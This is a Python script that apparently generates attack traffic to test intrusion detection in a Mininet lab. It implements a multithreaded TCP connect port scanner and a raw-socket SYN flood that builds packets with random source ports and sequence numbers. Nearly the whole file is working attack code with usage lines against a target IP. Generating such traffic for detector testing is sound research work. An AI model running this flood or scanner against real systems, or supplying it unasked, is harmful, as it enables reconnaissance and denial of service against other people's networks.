#!/usr/bin/env python3
"""
Attack generators that differ from hping3 and nmap (generalization tests).

  connscan  TCP connect() scan: full handshakes in random port order
            python3 alt_attacks.py connscan 10.0.1.3 --ports 1-1024 --workers 64
            python3 alt_attacks.py connscan 10.0.1.3 --ports 1-200 --delay 0.5   (slow)
  synflood  raw-socket SYN flood, random source ports and sequence numbers
            python3 alt_attacks.py synflood 10.0.1.3 --port 8080 --rate 500

Run inside a Mininet host (root). Stops on SIGINT/SIGTERM or after --duration.
"""
import argparse
import random
import signal
import socket
import struct
import sys
import threading
import time

STOP = threading.Event()
signal.signal(signal.SIGTERM, lambda *a: STOP.set())
signal.signal(signal.SIGINT, lambda *a: STOP.set())


def parse_ports(spec):
    out = []
    for part in spec.split(","):
        a, _, b = part.partition("-")
        out.extend(range(int(a), int(b or a) + 1))
    return out


def connscan(target, ports, delay, workers, timeout):
    random.shuffle(ports)
    lock = threading.Lock()
    it = iter(ports)
    found = []

    def worker():
        while not STOP.is_set():
            with lock:
                p = next(it, None)
            if p is None:
                return
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                if s.connect_ex((target, p)) == 0:
                    found.append(p)
            except OSError:
                pass
            finally:
                s.close()
            if delay:
                STOP.wait(delay)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(max(1, workers))]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    print(f"connscan {target}: {len(ports)} ports, open {sorted(found)}")


def checksum(data):
    if len(data) % 2:
        data += b"\0"
    s = sum(struct.unpack(f"!{len(data) // 2}H", data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def syn_packet(src, dst, sport, dport):
    seq = random.randint(0, 2**32 - 1)
    tcp = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 5 << 4, 0x02, 64240, 0, 0)
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp)) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), random.randint(0, 65535), 0,
                     random.choice((64, 128)), 6, 0, socket.inet_aton(src), socket.inet_aton(dst))
    ip = ip[:10] + struct.pack("!H", checksum(ip)) + ip[12:]
    return ip + tcp


def local_ip_for(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    finally:
        s.close()


def synflood(target, port, rate, duration):
    src = local_ip_for(target)
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    interval, n, t0 = 1.0 / rate, 0, time.time()
    nxt = t0
    while not STOP.is_set() and (duration is None or time.time() - t0 < duration):
        s.sendto(syn_packet(src, target, random.randint(1024, 65535), port), (target, 0))
        n += 1
        nxt += interval
        d = nxt - time.time()
        if d > 0:
            time.sleep(d)
    print(f"synflood {src}->{target}:{port}: {n} SYNs in {time.time() - t0:.1f}s")


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[1])
    sub = ap.add_subparsers(dest="mode", required=True)
    c = sub.add_parser("connscan"); c.add_argument("target")
    c.add_argument("--ports", default="1-1024"); c.add_argument("--delay", type=float, default=0)
    c.add_argument("--workers", type=int, default=1); c.add_argument("--timeout", type=float, default=1.0)
    f = sub.add_parser("synflood"); f.add_argument("target")
    f.add_argument("--port", type=int, default=80); f.add_argument("--rate", type=float, default=500)
    f.add_argument("--duration", type=float, default=None)
    a = ap.parse_args()
    if a.mode == "connscan":
        connscan(a.target, parse_ports(a.ports), a.delay, a.workers if not a.delay else 1, a.timeout)
    else:
        synflood(a.target, a.port, a.rate, a.duration)


if __name__ == "__main__":
    sys.exit(main())
